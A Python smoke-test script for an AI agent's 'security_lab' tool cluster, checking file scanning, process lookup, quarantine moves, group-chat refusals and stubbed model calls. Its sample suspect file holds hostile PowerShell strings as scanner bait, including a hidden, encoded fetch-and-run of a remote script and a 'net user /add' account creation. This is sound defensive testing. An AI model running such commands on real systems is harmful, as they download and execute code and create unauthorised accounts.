"""Manual smoke for the `security_lab` cluster (roadmap Phase 1 step 7 gate).

Run directly: python tests/gui_security_lab_cluster_smoke.py
Not named test_*.py so unittest discovery does not import it.

Drives all four acts through the real dispatcher, the real group gates, the real
step-line renderer, the real verification adapter and the real `security_tools`
handlers. Outcomes are read off effects rather than off the handler's sentence,
because a handler that lies about its own work still returns a plausible string:
`scan` is confirmed by the SHA256 the smoke computes itself from the same bytes,
`process` by the live PID the interpreter is running under, and `quarantine` by
where the file's bytes actually are before and after the call. The unit suite
(`tests/test_security_lab_cluster.py`) patches every handler; nothing here does.

`QUARANTINE_DIR` is redirected into a temp directory for this process only, so the
move is real and reversible and `Downloads\\Quarantine` is never touched. Two files
are moved, one per spelling, which also proves the alias path end to end.

Nothing here reaches the network or a provider. The three paid boundaries are
stubbed with recorders — including `_autonomous_native_reply`, which a refused
claim still reaches when the turn loop decides to answer on its own — and the
native transport raises on contact, so a leg that accidentally dials the model
fails loudly instead of spending money.

Two couplings this collapse could have broken quietly are pinned as live effects:
the GUI's `/scan`, `/quarantine` and `/quarantine-list` slash commands call the
`security_tools` functions directly (agent_gui_qt.py:6353-6369), which only still
works because the collapse left the functions in place, and the group gate resolves
the alias *before* it consults `SAFE_GROUP_TOOLS`, so a name that was never
group-safe must not become group-safe by being renamed.
"""
import hashlib
import os
import sys
import time
import unittest  # noqa: F401  (kept for parity with the other smokes' imports)
from pathlib import Path

os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")

ROOT = Path(r"C:\Users\USER\AgentBot")
sys.path.insert(0, str(ROOT))

from PySide6.QtWidgets import QApplication  # noqa: E402

import agent  # noqa: E402
import agent_gui_qt as g  # noqa: E402
import native_tools  # noqa: E402
import prompt_router  # noqa: E402
import security_tools as st  # noqa: E402
import verification_adapter as va  # noqa: E402

app = QApplication([])
w = g.AgentWindow()
w.show()

WORK = Path(os.environ.get("TEMP", str(ROOT))) / ("kestrel_security_lab_smoke_"
                                                  + str(int(time.time())))
WORK.mkdir(parents=True, exist_ok=True)
QUAR = WORK / "Quarantine"

SENTINEL = "KESTREL SECURITY LAB SMOKE 7C44"
BODY = "\n".join([
    SENTINEL,
    "powershell -enc AAAA",
    "-windowstyle hidden",
    "Invoke-Expression (DownloadString 'http://example.invalid/a')",
    "reg add HKCU\\Software\\Kestrel",
    "net user kestrel /add",
]).encode("utf-8")

results = []
provider_hits = []
transport_hits = []
code = 1


def pump(times=10, pause=0.01):
    for _ in range(times):
        app.processEvents()
        time.sleep(pause)


pump(30)
assert w.isVisible(), "window never showed"


def check(label, got, want):
    ok = got == want
    results.append((label, ok, got))
    print("%-52s %s  got=%r" % (label, "PASS" if ok else "FAIL", got))


def call(action, text=None):
    payload = {"tool": "security_lab", "action": action}
    if text is not None:
        payload["input"] = text
    return payload


def retired(name, text):
    return {"tool": name, "input": text}


def write_file(name, payload=BODY):
    path = WORK / name
    path.write_bytes(payload)
    return path


def _stub_llm(prompt):
    provider_hits.append(("ask_llm_direct", prompt))
    return "stubbed"


def _stub_native(messages):
    provider_hits.append(("autonomous", len(messages)))
    return "DONE"


def _no_transport(*args, **kwargs):
    transport_hits.append(args)
    raise AssertionError("a security_lab smoke leg reached the provider transport")


real_llm = agent.ask_llm_direct
real_native = agent._autonomous_native_reply
real_transport = agent._call_deepseek_native
real_group_mode = agent.GROUP_MODE
real_quarantine_dir = st.QUARANTINE_DIR

agent.ask_llm_direct = _stub_llm
agent._autonomous_native_reply = _stub_native
agent._call_deepseek_native = _no_transport
st.QUARANTINE_DIR = str(QUAR)


def drive(request, action, timeout=120):
    """One real turn whose planner is scripted to the given action."""
    seen = {"n": 0}
    final = {"tool": "done", "input": "smoke finished"}

    def scripted(user_request, context, max_retries=2):
        seen["n"] += 1
        return (action, None) if seen["n"] == 1 else (final, None)

    assert not prompt_router.requires_react_loop(request), (
        f"{request!r} routes to the autonomous loop, not this turn")
    real_planner = agent.get_valid_action
    agent.get_valid_action = scripted
    try:
        w._start_agent_turn(request, persist_history=False)
        deadline = time.time() + timeout
        while w._processing and time.time() < deadline:
            pump(5)
    finally:
        agent.get_valid_action = real_planner
    assert not w._processing, f"turn did not finish: {request}"
    assert seen["n"] >= 1, "the loop never asked for an action"
    steps = list(w._live_steps)
    print(f"\n--- {request}")
    for line in steps:
        print("   ", line[:170])
    return steps


def heads(steps):
    return [line.split(" -> ")[0][len("Action: "):]
            for line in steps if line.startswith("Action: ")]


try:
    # 1. `scan` reads real bytes: the report's hash is the one the smoke computes,
    #    so a handler that returned a canned sentence for any input fails here.
    target = write_file("suspect.exe")
    want_sha = hashlib.sha256(BODY).hexdigest()
    report = agent.execute_tool(call("scan", str(target)))
    check("scan_reports_the_real_hash", want_sha in report, True)
    check("scan_reports_the_real_size", f"{len(BODY):,} bytes" in report, True)
    check("scan_names_the_sentinel_strings",
          [s for s in ("powershell -enc", "-windowstyle hidden", "net user")
           if s in report],
          ["powershell -enc", "-windowstyle hidden", "net user"])
    check("scan_reaches_a_verdict", "Verdict:" in report, True)
    check("scan_is_not_read_only_by_accident", "ERROR" in report[:6], False)

    # 2. The cluster head the GUI actually logged, in both spellings, parses back
    #    to the cluster and the act the turn asked for.
    steps = drive("scan the file suspect.exe please",
                  call("scan", str(target)))
    check("cluster_head_renders_with_the_act",
          any(h.startswith("security_lab[scan](") for h in heads(steps)), True)
    parsed = [native_tools.parse_action_line(line) for line in steps
              if line.startswith("Action: security_lab[scan]")]
    check("cluster_head_parses_back",
          [[p.get("tool"), p.get("action")] for p in parsed if p]
          == [["security_lab", "scan"]], True)

    steps = drive("check the file suspect.exe with the old tool name",
                  retired("scan_file", str(target)))
    check("retired_head_keeps_its_name_and_gains_the_act",
          any(h.startswith("scan_file[scan](") for h in heads(steps)), True)

    # 3. `process` reads the live process table: this interpreter's own PID is the
    #    positive control, and a name that matches nothing says so.
    here = str(os.getpid())
    proc = agent.execute_tool(call("process", here))
    check("process_finds_this_pid", f"PID {here}:" in proc, True)
    check("process_reports_its_exe", "path:" in proc or "user:" in proc, True)
    check("process_missing_name_says_so",
          agent.execute_tool(call("process", "kestrel-no-such-proc")).startswith(
              "No running process matches"), True)
    # A numeric input naming no live process raises out of `psutil.Process`
    # instead of answering: `scan_process` guards the name search, never the PID
    # lookup (security_tools.py:179-183). Re-run against fc45feb, which raises the
    # same way, so the collapse inherits the behavior rather than causing it.
    # Spec §14 records it as a finding; a rename cluster does not change it.
    try:
        agent.execute_tool(call("process", "99999999"))
        dead_pid_raised = False
    except Exception:
        dead_pid_raised = True
    check("a_dead_pid_still_raises_as_it_did_pre_collapse", dead_pid_raised, True)
    check("retired_process_spelling_matches",
          agent.execute_tool(retired("scan_process", here)).splitlines()[1:],
          proc.splitlines()[1:])

    # 4. `quarantine` moves the bytes. The source is gone, the destination holds
    #    identical bytes, and the report names both paths rather than asserting it
    #    worked.
    moved = write_file("payload.dll")
    out = agent.execute_tool(call("quarantine", str(moved)))
    check("quarantine_report_names_both_paths",
          str(moved) in out and out.startswith("Quarantined:"), True)
    check("quarantine_source_is_gone", moved.exists(), False)
    dest_files = sorted(QUAR.iterdir())
    check("quarantine_moved_exactly_one_file", len(dest_files), 1)
    check("quarantine_bytes_survived",
          dest_files and dest_files[0].read_bytes() == BODY, True)

    # 5. `quarantine_list` takes no input and shows what is really there, in the
    #    order the directory holds it. The retired spelling must agree.
    listing = agent.execute_tool(call("quarantine_list"))
    check("quarantine_list_shows_the_moved_file",
          dest_files and dest_files[0].name in listing, True)
    check("quarantine_list_counts_it", "(1)" in listing, True)
    check("retired_list_spelling_agrees",
          agent.execute_tool(retired("list_quarantine", "")), listing)
    # A call with no act is refused by the schema before any handler runs, which is
    # what keeps the argument-free `quarantine_list` from swallowing stray text.
    bare = agent.execute_tool({"tool": "security_lab", "input": "C:\\x\\a.exe"})
    check("the_bare_cluster_is_refused_by_the_schema",
          bare.startswith("ERROR: Invalid input for security_lab.")
          and '"required": ["action"]' in bare, True)

    # 6. A retired name moves bytes too: same handler, reached through ALIASES.
    moved2 = write_file("second.exe")
    out2 = agent.execute_tool(retired("quarantine_file", str(moved2)))
    check("retired_quarantine_moves_the_file", out2.startswith("Quarantined:"), True)
    check("retired_quarantine_source_is_gone", moved2.exists(), False)
    check("two_files_in_quarantine", len(sorted(QUAR.iterdir())), 2)
    check("quarantine_list_now_counts_two", "(2)" in
          agent.execute_tool(call("quarantine_list")), True)

    # 7. The refusals change nothing. A blank path and a path that does not exist
    #    must not create the quarantine directory nor touch the file that is there.
    kept = write_file("keepme.txt", b"not a threat " + SENTINEL.encode())
    before = sorted(p.name for p in QUAR.iterdir())
    blank = agent.execute_tool(call("quarantine", "   "))
    missing = agent.execute_tool(call("quarantine", str(WORK / "nope.exe")))
    empty_scan = agent.execute_tool(call("scan", ""))
    empty_process = agent.execute_tool(call("process", ""))
    check("blank_quarantine_refused", blank.startswith("ERROR: security_lab"), True)
    check("missing_quarantine_refused",
          missing.startswith("ERROR: not a file:"), True)
    check("blank_scan_refused", empty_scan.startswith("ERROR: security_lab"), True)
    check("blank_process_refused",
          empty_process.startswith("ERROR: security_lab"), True)
    check("refusals_moved_nothing", sorted(p.name for p in QUAR.iterdir()), before)
    check("refusals_left_the_kept_file", kept.exists() and
          kept.read_bytes().startswith(b"not a threat"), True)

    # 8. Group gate, through the real dispatcher. None of the four names was
    #    group-allowed before the collapse, so all four acts are refused under
    #    both spellings and the bare cluster adds no capability. The refusal names
    #    the tool, not the act: `images` gets `images[describe]` because it holds a
    #    partial allowlist row, and a wholly-unsafe cluster has no act to quote.
    agent.GROUP_MODE = True
    refusals = []
    for label, payload in (("scan", call("scan", str(kept))),
                           ("process", call("process", here)),
                           ("quarantine", call("quarantine", str(kept))),
                           ("quarantine_list", call("quarantine_list"))):
        out = agent.execute_tool(payload)
        refusals.append((label, out.startswith(
            "ERROR: Tool 'security_lab' is disabled in group chats.")))
    check("group_refuses_every_act", refusals,
          [("scan", True), ("process", True), ("quarantine", True),
           ("quarantine_list", True)])
    bare_group = agent.execute_tool({"tool": "security_lab", "input": str(kept)})
    check("group_refuses_the_bare_cluster", bare_group.startswith(
        "ERROR: Tool 'security_lab' is disabled in group chats."), True)
    retired_out = agent.execute_tool(retired("scan_file", str(kept)))
    check("group_refuses_a_retired_spelling", retired_out.startswith(
        "ERROR: Tool 'security_lab' is disabled in group chats."), True)
    check("group_refused_quarantine_moved_nothing", kept.exists(), True)
    check("cluster_is_not_group_safe", "security_lab" in agent.SAFE_GROUP_TOOLS,
          False)
    check("no_group_action_row_for_the_cluster",
          "security_lab" in agent.GROUP_SAFE_ACTIONS, False)
    check("no_member_keeps_a_group_row",
          [n for n in ("scan_file", "scan_process", "quarantine_file",
                       "list_quarantine") if n in agent.SAFE_GROUP_TOOLS], [])
    agent.GROUP_MODE = False

    # 9. The verifier sees one act per spelling and no drift between them. Three
    #    acts classify read_only (the honest gain of declaring per-act effects),
    #    `quarantine` stays a write, and a write claim never becomes self-evident
    #    by being renamed.
    check("effect_class_per_act",
          {a: agent.TOOL_REGISTRY.get("security_lab").action_effects[a]
           for a in ("scan", "process", "quarantine", "quarantine_list")},
          {"scan": "read_only", "process": "read_only",
           "quarantine": "write", "quarantine_list": "read_only"})
    check("worst_act_classes_the_cluster",
          agent.TOOL_REGISTRY.get("security_lab").effect_class, "write")
    check("reads_are_read_only_to_the_verifier",
          [va.tool_is_read_only("security_lab", call(a, str(kept) if a == "scan"
                                                     else here))
           for a in ("scan", "process", "quarantine_list")], [True, True, True])
    check("quarantine_is_not_read_only",
          va.tool_is_read_only("security_lab", call("quarantine", str(kept))), False)
    drift = []
    for act, old in (("scan", "scan_file"), ("process", "scan_process"),
                     ("quarantine", "quarantine_file"),
                     ("quarantine_list", "list_quarantine")):
        if (sorted(va._actions_for("security_lab", call(act, str(kept))))
                != sorted(va._actions_for(old, {"input": str(kept)}))):
            drift.append(act)
    check("no_verifier_drift_between_spellings", drift, [])
    check("a_quarantine_claim_needs_evidence",
          "read" in va._actions_for("security_lab", call("quarantine", str(kept))),
          False)

    # 10. The catalog: the cluster is advertised, the four members are not, and the
    #     tokens the retired spellings carried for free still reach the cluster.
    #     `build_tools` derives tokens from `name.split("_")` plus EXTRA_KEYWORDS
    #     (prompt_catalog.py:241), so a rowless cluster would lose "quarantine".
    advertised = [n.strip() for n in agent._PROMPT_TOOL_NAMES.split(",")]
    check("cluster_is_advertised", "security_lab" in advertised, True)
    check("retired_names_are_not_advertised",
          [n for n in ("scan_file", "scan_process", "quarantine_file",
                       "list_quarantine") if n in advertised], [])
    import prompt_catalog as pc
    built = {t.name: t for t in pc.build_tools(frozenset(agent.VALID_TOOLS))}
    check("cluster_is_in_the_built_catalog", "security_lab" in built, True)
    tokens = set(built["security_lab"].keywords)
    check("the_free_name_tokens_are_replaced",
          sorted(t for t in ("scan", "process", "quarantine", "file", "list",
                             "malware", "virus") if t not in tokens), [])
    check("no_member_survives_as_a_description_row",
          [n for n in ("scan_file", "scan_process", "quarantine_file",
                       "list_quarantine")
           if n in getattr(pc, "DESCRIPTIONS", {})], [])
    check("explicit_mention_still_routes",
          "security_lab" in prompt_router.explicitly_requested_tool_names(
              "use security_lab to quarantine that file", agent.VALID_TOOLS), True)

    # 11. The GUI slash commands reach the functions directly, so the collapse only
    #     spared them by leaving `security_tools` intact. Real file, real move. The
    #     command result is not a return value: `_finish_slash_command` bubbles it
    #     and appends `System: <result>` to the history, so that is what is read.
    #     `get_agent` is stubbed for these legs because the real one would persist
    #     this scratch exchange into the live conversation store.
    class _NoStore:
        @staticmethod
        def save_conversation_history(history):
            pass

    real_get_agent = g.get_agent
    g.get_agent = lambda: _NoStore()
    # Metadata only: the conversation store is never read or printed here.
    conv_path = Path(agent._conversation_file())
    conv_before = conv_path.stat().st_mtime_ns if conv_path.exists() else None
    conv_size = conv_path.stat().st_size if conv_path.exists() else None
    try:
        slash_target = write_file("slash.exe")
        depth = len(w.conversation_history)
        w._handle_slash_command(f"/scan {slash_target}")
        reply = w.conversation_history[-1][len("System: "):]
        check("slash_scan_bubbles_a_reply", len(w.conversation_history), depth + 2)
        check("slash_scan_reports_the_real_hash", want_sha in reply, True)
        check("slash_scan_result_reaches_the_bubble",
              "Verdict:" in reply, True)
        check("slash_scan_consumed_nothing", slash_target.exists(), True)
        w._handle_slash_command(f"/quarantine {slash_target}")
        check("slash_quarantine_moved_the_file", slash_target.exists(), False)
        w._handle_slash_command("/quarantine-list")
        check("slash_quarantine_list_shows_three",
              "(3)" in w.conversation_history[-1][len("System: "):], True)
        w._handle_slash_command("/quarantine")
        check("slash_quarantine_needs_an_argument",
              w.conversation_history[-1][len("System: "):].startswith("ERROR:"),
              True)
    finally:
        g.get_agent = real_get_agent
    check("slash_legs_never_reached_the_conversation_store",
          (conv_path.stat().st_mtime_ns if conv_path.exists() else None,
           conv_path.stat().st_size if conv_path.exists() else None),
          (conv_before, conv_size))

    # 12. No provider was dialled and nothing left the machine. The transport floor
    #     is checked still-installed so a leg that swapped it out cannot hide.
    check("paid_boundaries_never_ran", provider_hits, [])
    check("provider_transport_never_ran", transport_hits, [])
    check("transport_floor_held_to_the_end",
          agent._call_deepseek_native is _no_transport, True)

    failed = [label for label, ok, _ in results if not ok]
    print(f"\n{len(results) - len(failed)}/{len(results)} checks passed")
    for label in failed:
        got = next(g for l, o, g in results if l == label)
        print("  FAILED:", label, "got=", repr(got)[:200])
    code = 0 if not failed else 1
finally:
    agent.ask_llm_direct = real_llm
    agent._autonomous_native_reply = real_native
    agent._call_deepseek_native = real_transport
    agent.GROUP_MODE = real_group_mode
    st.QUARANTINE_DIR = real_quarantine_dir
    print("quarantine dir:", QUAR, "left:", sorted(p.name for p in QUAR.iterdir())
          if QUAR.exists() else "(absent)")
    print("real quarantine dir untouched:",
          not os.path.exists(real_quarantine_dir) or
          sorted(os.listdir(real_quarantine_dir)) or "(empty)")
    import shutil
    shutil.rmtree(WORK, ignore_errors=True)
    print("temp dir gone:", not WORK.exists())

sys.exit(code)
